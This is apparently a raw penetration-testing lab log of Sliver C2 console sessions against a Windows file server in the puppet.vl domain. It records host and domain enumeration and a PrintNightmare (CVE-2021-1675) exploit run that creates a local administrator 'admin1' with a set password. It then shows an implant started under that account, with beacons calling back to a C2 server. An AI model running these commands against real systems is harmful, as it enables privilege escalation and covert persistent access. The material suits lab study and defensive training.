[*] Active session BLUSHING_ERROR (102be214-d74c-4725-a447-91b830465330)

sliver (BLUSHING_ERROR) > 
```

```jsx
sliver (BLUSHING_ERROR) > shell

? This action is bad OPSEC, are you an adult? Yes

[*] Wait approximately 10 seconds after exit, and press <enter> to continue
[*] Opening shell tunnel (EOF to exit) ...

[*] Started remote shell with pid 2460

PS C:\Windows\system32>
```

```jsx
PS C:\Windows\system32> whoami /all
whoami /all

USER INFORMATION
----------------

User Name          SID                                           
================== ==============================================
puppet\bruce.smith S-1-5-21-3066630505-2324057459-3046381011-1126

GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                            Attributes                                        
========================================== ================ ============================================== ==================================================
Everyone                                   Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE                   Well-known group S-1-5-4                                        Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                              Well-known group S-1-2-1                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group
LOCAL                                      Well-known group S-1-2-0                                        Mandatory group, Enabled by default, Enabled group
PUPPET\employees                           Group            S-1-5-21-3066630505-2324057459-3046381011-1105 Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity Well-known group S-1-18-1                                       Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level     Label            S-1-16-8192                                                                                      

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State   
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled

USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
PS C:\Windows\system32> ipconfig /all
ipconfig /all

Windows IP Configuration

   Host Name . . . . . . . . . . . . : File01
   Primary Dns Suffix  . . . . . . . : puppet.vl
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No
   DNS Suffix Search List. . . . . . : puppet.vl

Ethernet adapter Ethernet0 2:

   Connection-specific DNS Suffix  . : 
   Description . . . . . . . . . . . : vmxnet3 Ethernet Adapter
   Physical Address. . . . . . . . . : A2-DE-AD-24-51-A0
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
   Link-local IPv6 Address . . . . . : fe80::3ae:ec37:7f46:837c%3(Preferred) 
   IPv4 Address. . . . . . . . . . . : 172.16.40.50(Preferred) 
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 
   DHCPv6 IAID . . . . . . . . . . . : 134238294
   DHCPv6 Client DUID. . . . . . . . : 00-01-00-01-2E-87-26-99-00-0C-29-8F-31-EA
   DNS Servers . . . . . . . . . . . : 172.16.40.5
   NetBIOS over Tcpip. . . . . . . . : Enabled
PS C:\Windows\system32> hostname
hostname
File01
PS C:\Windows\system32> route print 
route print
===========================================================================
Interface List
  3...a2 de ad 24 51 a0 ......vmxnet3 Ethernet Adapter
  1...........................Software Loopback Interface 1
===========================================================================

IPv4 Route Table
===========================================================================
Active Routes:
Network Destination        Netmask          Gateway       Interface  Metric
        127.0.0.0        255.0.0.0         On-link         127.0.0.1    331
        127.0.0.1  255.255.255.255         On-link         127.0.0.1    331
  127.255.255.255  255.255.255.255         On-link         127.0.0.1    331
      172.16.40.0    255.255.255.0         On-link      172.16.40.50    271
     172.16.40.50  255.255.255.255         On-link      172.16.40.50    271
    172.16.40.255  255.255.255.255         On-link      172.16.40.50    271
        224.0.0.0        240.0.0.0         On-link         127.0.0.1    331
        224.0.0.0        240.0.0.0         On-link      172.16.40.50    271
  255.255.255.255  255.255.255.255         On-link         127.0.0.1    331
  255.255.255.255  255.255.255.255         On-link      172.16.40.50    271
===========================================================================
Persistent Routes:
  None

IPv6 Route Table
===========================================================================
Active Routes:
 If Metric Network Destination      Gateway
  1    331 ::1/128                  On-link
  3    271 fe80::/64                On-link
  3    271 fe80::3ae:ec37:7f46:837c/128
                                    On-link
  1    331 ff00::/8                 On-link
  3    271 ff00::/8                 On-link
===========================================================================
Persistent Routes:
  None
PS C:\Windows\system32> net user
net user

User accounts for \\FILE01

-------------------------------------------------------------------------------
Administrator            DefaultAccount           Guest                    
WDAGUtilityAccount       
The command completed successfully.

PS C:\Windows\system32> net group "Domain Admins" /domain
net group "Domain Admins" /domain
The request will be processed at a domain controller for domain puppet.vl.

Group name     Domain Admins
Comment        Designated administrators of the domain

Members

-------------------------------------------------------------------------------
Administrator            
The command completed successfully.

PS C:\Windows\system32> net group "Domain Computers" /domain
net group "Domain Computers" /domain
The request will be processed at a domain controller for domain puppet.vl.

Group name     Domain Computers
Comment        All workstations and servers joined to the domain

-------------------------------------------------------------------------------
FILE01$                  PUPPET$                  
The command completed successfully.

PS C:\Windows\system32> 
```

```jsx
PS C:\Windows\system32> tasklist /svc
tasklist /svc

Image Name                     PID Services                                    
========================= ======== ============================================
System Idle Process              0 N/A                                         
System                           4 N/A                                         
Registry                       100 N/A                                         
smss.exe                       308 N/A                                         
csrss.exe                      428 N/A                                         
csrss.exe                      528 N/A                                         
wininit.exe                    552 N/A                                         
winlogon.exe                   600 N/A                                         
services.exe                   672 N/A                                         
lsass.exe                      688 KeyIso, Netlogon, SamSs                     
svchost.exe                    800 BrokerInfrastructure, DcomLaunch, LSM,      
                                   PlugPlay, Power, SystemEventsBroker         
fontdrvhost.exe                824 N/A                                         
fontdrvhost.exe                832 N/A                                         
svchost.exe                    904 RpcEptMapper, RpcSs                         
svchost.exe                   1008 DsmSvc, gpsvc, IKEEXT, iphlpsvc, ProfSvc,   
                                   Schedule, SENS, SessionEnv,                 
                                   ShellHWDetection, Themes, TokenBroker,      
                                   UserManager, UsoSvc, Winmgmt, WpnService    
svchost.exe                   1016 TermService                                 
svchost.exe                    416 DsSvc, NcbService, PcaSvc, SysMain,         
                                   TabletInputService, TrkWks, UALSVC,         
                                   UmRdpService                                
svchost.exe                    792 Dhcp, EventLog, lmhosts, TimeBrokerSvc,     
                                   WinHttpAutoProxySvc                         
svchost.exe                    716 CDPSvc, DispBrokerDesktopSvc, EventSystem,  
                                   FontCache, LicenseManager, netprofm, nsi,   
                                   SstpSvc                                     
svchost.exe                    696 W32Time                                     
svchost.exe                   1100 CryptSvc, Dnscache, LanmanWorkstation,      
                                   NlaSvc, WinRM                               
dwm.exe                       1200 N/A                                         
svchost.exe                   1244 BFE, mpssvc                                 
svchost.exe                   1384 Wcmsvc                                      
svchost.exe                   1644 PolicyAgent                                 
svchost.exe                   1728 CertPropSvc, RasMan                         
spoolsv.exe                   1776 Spooler                                     
svchost.exe                   1848 DiagTrack                                   
svchost.exe                   1860 CoreMessagingRegistrar, DPS                 
svchost.exe                   1908 camsvc, StateRepository                     
vm3dservice.exe               1984 vm3dservice                                 
vmtoolsd.exe                  2000 VMTools                                     
VGAuthService.exe             1068 VGAuthService                               
svchost.exe                   1368 LanmanServer                                
vm3dservice.exe               2204 N/A                                         
dllhost.exe                   2940 COMSysApp                                   
AggregatorHost.exe            3032 N/A                                         
msdtc.exe                     2744 MSDTC                                       
WmiPrvSE.exe                  2892 N/A                                         
ruby.exe                      3988 puppet                                      
svchost.exe                    684 StorSvc                                     
sihost.exe                    3108 N/A                                         
svchost.exe                   3612 CDPUserSvc_a4950, WpnUserService_a4950      
taskhostw.exe                 3268 N/A                                         
MicrosoftEdgeUpdate.exe       3216 N/A                                         
ctfmon.exe                    1568 N/A                                         
explorer.exe                  3212 N/A                                         
StartMenuExperienceHost.e     1252 N/A                                         
TextInputHost.exe             3148 N/A                                         
RuntimeBroker.exe             1260 N/A                                         
SearchApp.exe                 4180 N/A                                         
RuntimeBroker.exe             4312 N/A                                         
RuntimeBroker.exe             4508 N/A                                         
vmtoolsd.exe                  4916 N/A                                         
svchost.exe                   4104 cbdhsvc_a4950                               
puppet-update.exe             4460 N/A                                         
puppet-update.exe             4684 N/A                                         
puppet-update.exe             1124 N/A                                         
puppet-update.exe             2012 N/A                                         
puppet-update.exe             2036 N/A                                         
powershell.exe                2872 N/A                                         
conhost.exe                   1772 N/A                                         
cmd.exe                       4592 N/A                                         
conhost.exe                   3480 N/A                                         
ruby.exe                      4680 N/A                                         
powershell.exe                2460 N/A                                         
conhost.exe                   2540 N/A                                         
cmd.exe                       4956 N/A                                         
conhost.exe                   5036 N/A                                         
ruby.exe                      4596 N/A                                         
tasklist.exe                  3864 N/A                                         
PS C:\Windows\system32> netstat -ano 
netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       904
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       1016
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       688
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       552
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       792
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       688
  TCP    0.0.0.0:49668          0.0.0.0:0              LISTENING       1776
  TCP    0.0.0.0:49669          0.0.0.0:0              LISTENING       1008
  TCP    0.0.0.0:49670          0.0.0.0:0              LISTENING       672
  TCP    0.0.0.0:49671          0.0.0.0:0              LISTENING       1644
  TCP    172.16.40.50:139       0.0.0.0:0              LISTENING       4
  TCP    172.16.40.50:50834     172.16.40.200:8140     ESTABLISHED     4680
  TCP    172.16.40.50:51024     172.16.40.200:8443     ESTABLISHED     4460
  TCP    [::]:135               [::]:0                 LISTENING       904
  TCP    [::]:445               [::]:0                 LISTENING       4
  TCP    [::]:3389              [::]:0                 LISTENING       1016
  TCP    [::]:5985              [::]:0                 LISTENING       4
  TCP    [::]:47001             [::]:0                 LISTENING       4
  TCP    [::]:49664             [::]:0                 LISTENING       688
  TCP    [::]:49665             [::]:0                 LISTENING       552
  TCP    [::]:49666             [::]:0                 LISTENING       792
  TCP    [::]:49667             [::]:0                 LISTENING       688
  TCP    [::]:49668             [::]:0                 LISTENING       1776
  TCP    [::]:49669             [::]:0                 LISTENING       1008
  TCP    [::]:49670             [::]:0                 LISTENING       672
  TCP    [::]:49671             [::]:0                 LISTENING       1644
  UDP    0.0.0.0:123            *:*                                    696
  UDP    0.0.0.0:500            *:*                                    1008
  UDP    0.0.0.0:3389           *:*                                    1016
  UDP    0.0.0.0:4500           *:*                                    1008
  UDP    0.0.0.0:5353           *:*                                    1100
  UDP    0.0.0.0:5355           *:*                                    1100
  UDP    0.0.0.0:55397          *:*                                    1100
  UDP    127.0.0.1:50164        127.0.0.1:50164                        688
  UDP    127.0.0.1:51368        127.0.0.1:51368                        1008
  UDP    172.16.40.50:137       *:*                                    4
  UDP    172.16.40.50:138       *:*                                    4
  UDP    [::]:123               *:*                                    696
  UDP    [::]:500               *:*                                    1008
  UDP    [::]:3389              *:*                                    1016
  UDP    [::]:4500              *:*                                    1008
  UDP    [::]:5353              *:*                                    1100
  UDP    [::]:5355              *:*                                    1100
  UDP    [::]:55397             *:*                                    1100
PS C:\Windows\system32> 
```

PS C:\Windows\system32> sc.exe qc puppet
sc.exe qc puppet
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: puppet
        TYPE               : 10  WIN32_OWN_PROCESS 
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : "C:\Program Files\Puppet Labs\Puppet\sys\ruby\bin\ruby.exe" -rubygems "C:\Program Files\Puppet Labs\Puppet\service\daemon.rb"
        LOAD_ORDER_GROUP   : 
        TAG                : 0
        DISPLAY_NAME       : Puppet Agent
        DEPENDENCIES       : 
        SERVICE_START_NAME : svc_puppet_win_t1@puppet.vl
PS C:\Windows\system32> Get-CimInstance Win32_Process | Where-Object {$_.Name -in @('puppet-update.exe','ruby.exe')} | Select-Object ProcessId,ParentProcessId,ExecutablePath,CommandLine | Format-List
Get-CimInstance Win32_Process | Where-Object {$_.Name -in @('puppet-update.exe','ruby.exe')} | Select-Object ProcessId,ParentProcessId,ExecutablePath,CommandLine | Format-List

ProcessId       : 3988
ParentProcessId : 672
ExecutablePath  : 
CommandLine     : 

ProcessId       : 4460
ParentProcessId : 4536
ExecutablePath  : C:\ProgramData\Puppet\puppet-update.exe
CommandLine     : "C:\ProgramData\Puppet\puppet-update.exe" 

ProcessId       : 4684
ParentProcessId : 4536
ExecutablePath  : C:\ProgramData\Puppet\puppet-update.exe
CommandLine     : "C:\ProgramData\Puppet\puppet-update.exe" 

ProcessId       : 1124
ParentProcessId : 4536
ExecutablePath  : C:\ProgramData\Puppet\puppet-update.exe
CommandLine     : "C:\ProgramData\Puppet\puppet-update.exe" 

ProcessId       : 2012
ParentProcessId : 4536
ExecutablePath  : C:\ProgramData\Puppet\puppet-update.exe
CommandLine     : "C:\ProgramData\Puppet\puppet-update.exe" 

ProcessId       : 2036
ParentProcessId : 4536
ExecutablePath  : C:\ProgramData\Puppet\puppet-update.exe
CommandLine     : "C:\ProgramData\Puppet\puppet-update.exe" 

PS C:\Windows\system32> puppet config print confdir
puppet config print confdir
C:/Users/bruce.smith/.puppetlabs/etc/puppet
PS C:\Windows\system32> puppet config print server
puppet config print server
puppet
PS C:\Windows\system32> puppet config print ssldir
puppet config print ssldir
C:/Users/bruce.smith/.puppetlabs/etc/puppet/ssl
PS C:\Windows\system32> Get-ChildItem C:\ProgramData\Puppet -Force
Get-ChildItem C:\ProgramData\Puppet -Force

    Directory: C:\ProgramData\Puppet

Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----        12/12/2025   6:57 AM       15915008 puppet-update.exe                                                    
-a----          9/4/2025   8:24 AM            651 puppet.ps1                                                           

PS C:\ProgramData\Puppet> type puppet.ps1
type puppet.ps1
$exePath = "C:\ProgramData\Puppet\puppet-update.exe"
$targetCount = 5

while ($true) {
    $processes = Get-Process -Name "puppet-update" -ErrorAction SilentlyContinue

    $currentCount = if ($processes) { $processes.Count } else { 0 }

    if ($currentCount -lt $targetCount) {
        $toStart = $targetCount - $currentCount
        Write-Host "Only $currentCount processes running. Starting $toStart more..."
        
        for ($i = 1; $i -le $toStart; $i++) {
            Start-Process -FilePath $exePath -WindowStyle Hidden
        }
    } else {
        Write-Host "$currentCount processes are running."
    }

    Start-Sleep -Seconds 30
}
PS C:\ProgramData\Puppet> 

PS C:\Windows\system32> Get-ChildItem C:\ProgramData\Puppet -Recurse -Force -ErrorAction SilentlyContinue | Select-Object FullName
Get-ChildItem C:\ProgramData\Puppet -Recurse -Force -ErrorAction SilentlyContinue | Select-Object FullName

FullName                               
--------                               
C:\ProgramData\Puppet\puppet-update.exe
C:\ProgramData\Puppet\puppet.ps1       

PS C:\Windows\system32> Get-Item C:\ProgramData\Puppet\puppet-update.exe | Format-List *
Get-Item C:\ProgramData\Puppet\puppet-update.exe | Format-List *

PSPath            : Microsoft.PowerShell.Core\FileSystem::C:\ProgramData\Puppet\puppet-update.exe
PSParentPath      : Microsoft.PowerShell.Core\FileSystem::C:\ProgramData\Puppet
PSChildName       : puppet-update.exe
PSDrive           : C
PSProvider        : Microsoft.PowerShell.Core\FileSystem
PSIsContainer     : False
Mode              : -a----
VersionInfo       : File:             C:\ProgramData\Puppet\puppet-update.exe
                    InternalName:     
                    OriginalFilename: 
                    FileVersion:      
                    FileDescription:  
                    Product:          
                    ProductVersion:   
                    Debug:            False
                    Patched:          False
                    PreRelease:       False
                    PrivateBuild:     False
                    SpecialBuild:     False
                    Language:         
                    
BaseName          : puppet-update
Target            : {}
LinkType          : 
Name              : puppet-update.exe
Length            : 15915008
DirectoryName     : C:\ProgramData\Puppet
Directory         : C:\ProgramData\Puppet
IsReadOnly        : False
Exists            : True
FullName          : C:\ProgramData\Puppet\puppet-update.exe
Extension         : .exe
CreationTime      : 10/12/2024 1:50:21 AM
CreationTimeUtc   : 10/12/2024 8:50:21 AM
LastAccessTime    : 12/12/2025 6:57:36 AM
LastAccessTimeUtc : 12/12/2025 2:57:36 PM
LastWriteTime     : 12/12/2025 6:57:36 AM
LastWriteTimeUtc  : 12/12/2025 2:57:36 PM
Attributes        : Archive, NotContentIndexed

PS C:\Windows\system32> sc.exe query Spooler
sc.exe query Spooler

SERVICE_NAME: Spooler 
        TYPE               : 110  WIN32_OWN_PROCESS  (interactive)
        STATE              : 4  RUNNING 
                                (STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
PS C:\Windows\system32> Get-Service Spooler
Get-Service Spooler

Status   Name               DisplayName                           
------   ----               -----------                           
Running  Spooler            Print Spooler                         

PS C:\Windows\system32> Get-Service Spooler
Get-Service Spooler

PS C:\Windows\system32> reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /s
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /s

HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint
    Restricted    REG_DWORD    0x1
    TrustedServers    REG_DWORD    0x0
    ServerList    REG_SZ    
    InForest    REG_DWORD    0x0
    NoWarningNoElevationOnInstall    REG_DWORD    0x1
    UpdatePromptSettings    REG_DWORD    0x1
    RestrictDriverInstallationToAdministrators    REG_DWORD    0x0

PS C:\Windows\system32> reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PackagePointAndPrint" /s
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PackagePointAndPrint" /s
ERROR: The system was unable to find the specified registry key or value.
PS C:\Windows\system32> systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
OS Name:                   Microsoft Windows Server 2022 Standard
OS Version:                10.0.20348 N/A Build 20348
PS C:\Windows\system32> 
```

https://github.com/SpecterOps/SharpHound/releases/tag/v2.16.0

https://github.com/itm4n/PrivescCheck/releases

https://github.com/calebstewart/CVE-2021-1675/blob/main/CVE-2021-1675.ps1

sliver (BLUSHING_ERROR) > execute -o -- cmd.exe /c "net user /domain"

[*] Output:
The request will be processed at a domain controller for domain puppet.vl.

User accounts for \\DC01.puppet.vl

-------------------------------------------------------------------------------
Administrator            Alan.Carr                Beth.Fletcher            
Brenda.Nicholls          Bruce.Smith              Callum.Barber            
Chloe.Powell             Damien.Brown             Elaine.Wilson            
Francis.Payne            George.Smith             Guest                    
Hannah.Begum             Joanne.Morris            Judith.Burton            
June.Lewis               Kelly.Rowe               krbtgt                   
Leigh.Coates             Leigh.Hamilton           Leonard.Woods            
Paige.Jones              Pamela.Oliver            Phillip.Rowe             
Richard.Buckley          root                     Simon.Parkes             
Stanley.White            svc_puppet_lin_t1        svc_puppet_win_t0        
svc_puppet_win_t1        Tracy.Roberts            
The command completed successfully.
```

```jsx
sliver (BLUSHING_ERROR) > execute -o -- powershell.exe -ExecutionPolicy Bypass -NoProfile -Command ". 'C:\Windows\Temp\CVE-2021-1675.ps1'; Invoke-Nightmare -NewUser admin1 -NewPassword 'password1'"

 ⠋  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠙  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠹  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠸  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠼  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠴  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠦  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠧  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠇  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠏  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠋  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠙  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE ⠹  Executing powershell.exe -ExecutionPolicy Bypass -NoProfile -Command . 'C:\Windows\Temp\CVE[*] Output:
[+] created payload at C:\Users\bruce.smith\AppData\Local\Temp\nightmare.dll
[+] using pDriverPath = "C:\Windows\System32\DriverStore\FileRepository\ntprint.inf_amd64_0a3468baaae9fedd\Amd64\mxdwdrv.dll"
[+] added user admin1 as local administrator
[+] deleting payload from C:\Users\bruce.smith\AppData\Local\Temp\nightmare.dll

sliver (BLUSHING_ERROR) >

```jsx
sliver (BLUSHING_ERROR) > execute -o -- cmd.exe /c "net localgroup Administrators"

[*] Output:
Alias name     Administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

-------------------------------------------------------------------------------
Administrator
PUPPET\admins_t1
PUPPET\Domain Admins
The command completed successfully.

sliver (BLUSHING_ERROR) > execute -o -- cmd.exe /c "dir C:\ProgramData\Puppet\puppet-update.exe"

[*] Output:
 Volume in drive C has no label.
 Volume Serial Number is B2BE-392E

 Directory of C:\ProgramData\Puppet

12/12/2025  07:57 AM        15,915,008 puppet-update.exe
               1 File(s)     15,915,008 bytes
               0 Dir(s)   5,730,820,096 bytes free

sliver (BLUSHING_ERROR) > execute -o -- powershell.exe -ExecutionPolicy Bypass -NoProfile -Command ". 'C:\Windows\Temp\CVE-2021-1675.ps1'; Invoke-Nightmare -NewUser admin1 -NewPassword 'P@ssw0rd'"

sliver (BLUSHING_ERROR) > execute -o -- cmd.exe /c "net user admin1"

[*] Output:
User name                    admin1
Full Name                    admin1
Comment                      
User's comment               
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            9/29/2026 10:03:37 PM
Password expires             Never
Password changeable          9/30/2026 10:03:37 PM
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script                 
User profile                 
Home directory               
Last logon                   Never

Logon hours allowed          All

Local Group Memberships      *Administrators       
Global Group memberships     *None                 
The command completed successfully.

sliver (BLUSHING_ERROR) > execute -o -- cmd.exe /c "net localgroup Administrators"

-------------------------------------------------------------------------------
admin1
Administrator
PUPPET\admins_t1
PUPPET\Domain Admins
The command completed successfully.

sliver (BLUSHING_ERROR) > 
sliver (BLUSHING_ERROR) > runas -d FILE01 -u admin1 -P "P@ssw0rd" -p C:\\ProgramData\\Puppet\\puppet-update.exe

[*] Successfully ran C:\ProgramData\Puppet\puppet-update.exe  on BLUSHING_ERROR

[*] Beacon 6b4df07e BLUSHING_ERROR - 172.16.40.50:50677 (File01) - windows/amd64 - Wed, 30 Sep 2026 01:06:13 EDT

 ID         Transport   Remote Address       Hostname   Username             Operating System   Health  
========== =========== ==================== ========== ==================== ================== =========
 43c2cc17   mtls        172.16.40.50:50061   File01     PUPPET\bruce.smith   windows/amd64      [ALIVE] 
 f83c8072   mtls        172.16.40.50:50054   File01     PUPPET\bruce.smith   windows/amd64      [ALIVE] 
 963884a1   mtls        172.16.40.50:50055   File01     PUPPET\bruce.smith   windows/amd64      [ALIVE] 

sliver (BLUSHING_ERROR) > beacons

 ID         Name             Transport   Hostname   Username             Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ==================== ================== =============== ===============
 c2bc9d9f   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      18s             56s           
 7f369ddc   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      55s             12s           
 f9359c28   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      36s             42s           
 b6c9c08a   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      57s             5s            
 32980854   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      25s             37s           
 6b4df07e   BLUSHING_ERROR   mtls        File01     <err>                windows/amd64      13s             59s           

 ID         Name             Tasks   Transport   Remote Address       Hostname   Username             Operating System   Locale   Last Check-In                             Next Check-In                         
========== ================ ======= =========== ==================== ========== ==================== ================== ======== ========================================= =======================================
 c2bc9d9f   BLUSHING_ERROR   3/3     mtls        172.16.40.50:49726   File01     PUPPET\bruce.smith   windows/amd64      en-US    Wed Sep 30 01:06:07 EDT 2026 (29s ago)    Wed Sep 30 01:07:21 EDT 2026 (in 45s) 
 7f369ddc   BLUSHING_ERROR   0/0     mtls        172.16.40.50:49722   File01     PUPPET\bruce.smith   windows/amd64      en-US    Wed Sep 30 01:05:30 EDT 2026 (1m6s ago)   Wed Sep 30 01:06:37 EDT 2026 (in 1s)  
 f9359c28   BLUSHING_ERROR   0/0     mtls        172.16.40.50:49725   File01     PUPPET\bruce.smith   windows/amd64      en-US    Wed Sep 30 01:05:49 EDT 2026 (47s ago)    Wed Sep 30 01:07:07 EDT 2026 (in 31s) 
 b6c9c08a   BLUSHING_ERROR   0/0     mtls        172.16.40.50:49723   File01     PUPPET\bruce.smith   windows/amd64      en-US    Wed Sep 30 01:05:28 EDT 2026 (1m8s ago)   Wed Sep 30 01:06:30 EDT 2026 (6s ago) 
 32980854   BLUSHING_ERROR   0/0     mtls        172.16.40.50:49724   File01     PUPPET\bruce.smith   windows/amd64      en-US    Wed Sep 30 01:06:00 EDT 2026 (36s ago)    Wed Sep 30 01:07:02 EDT 2026 (in 26s) 
 6b4df07e   BLUSHING_ERROR   0/0     mtls        172.16.40.50:50677   File01     <err>                windows/amd64      en-US    Wed Sep 30 01:06:12 EDT 2026 (24s ago)    Wed Sep 30 01:07:24 EDT 2026 (in 48s) 

 ID         Name             Transport   Remote Address       Hostname   Username             Operating System   Locale   Last Message                               Health  
========== ================ =========== ==================== ========== ==================== ================== ======== ========================================== =========
 43c2cc17   BLUSHING_ERROR   mtls        172.16.40.50:50061   File01     PUPPET\bruce.smith   windows/amd64      en-US    Wed Sep 30 01:05:05 EDT 2026 (1m42s ago)   [ALIVE] 
 f83c8072   BLUSHING_ERROR   mtls        172.16.40.50:50054   File01     PUPPET\bruce.smith   windows/amd64      en-US    Wed Sep 30 01:06:15 EDT 2026 (32s ago)     [ALIVE] 
 963884a1   BLUSHING_ERROR   mtls        172.16.40.50:50055   File01     PUPPET\bruce.smith   windows/amd64      en-US    Wed Sep 30 01:06:11 EDT 2026 (36s ago)     [ALIVE] 

sliver (BLUSHING_ERROR) > execute -o -- whoami

[*] Output:
puppet\bruce.smith

sliver (BLUSHING_ERROR) > use 6b4df07e

[*] Active beacon BLUSHING_ERROR (6b4df07e-15a4-49a7-ad53-7b06cada84f5)

sliver (BLUSHING_ERROR) > interactive

[*] Using beacon's active C2 endpoint: mtls://172.16.40.200:8443
[*] Tasked beacon BLUSHING_ERROR (ba67155b)

 ID         Transport   Remote Address       Hostname   Username             Operating System   Health  
========== =========== ==================== ========== ==================== ================== =========
 43c2cc17   mtls        172.16.40.50:50061   File01     PUPPET\bruce.smith   windows/amd64      [ALIVE] 
 963884a1   mtls        172.16.40.50:50055   File01     PUPPET\bruce.smith   windows/amd64      [ALIVE] 
 f83c8072   mtls        172.16.40.50:50054   File01     PUPPET\bruce.smith   windows/amd64      [ALIVE] 

sliver (BLUSHING_ERROR) > tasks

 ID         State     Message Type   Created                         Sent   Completed 
========== ========= ============== =============================== ====== ===========
 ba67155b   pending   OpenSession    Wed, 30 Sep 2026 01:07:44 EDT                    

[*] Session 1e1cf5b6 BLUSHING_ERROR - 172.16.40.50:50693 (File01) - windows/amd64 - Wed, 30 Sep 2026 01:08:37 EDT

 ID         Name             Transport   Hostname   Username             Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ==================== ================== =============== ===============
 c2bc9d9f   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      4s              1m7s          
 7f369ddc   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      39s             43s           
 f9359c28   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      25s             42s           
 b6c9c08a   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      23s             47s           
 32980854   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      11s             1m12s         
 6b4df07e   BLUSHING_ERROR   mtls        File01     <err>                windows/amd64      8s              8s            

sliver (BLUSHING_ERROR) > beacons watch

 ID         Name             Transport   Hostname   Username             Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ==================== ================== =============== ===============
 c2bc9d9f   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      12s             59s           
 7f369ddc   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      47s             35s           
 ID         Name             Transport   Hostname   Username             Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ==================== ================== =============== ===============
 c2bc9d9f   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      14s             57s           
 7f369ddc   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      49s
sliver (BLUSHING_ERROR) > use 1e1cf5b6

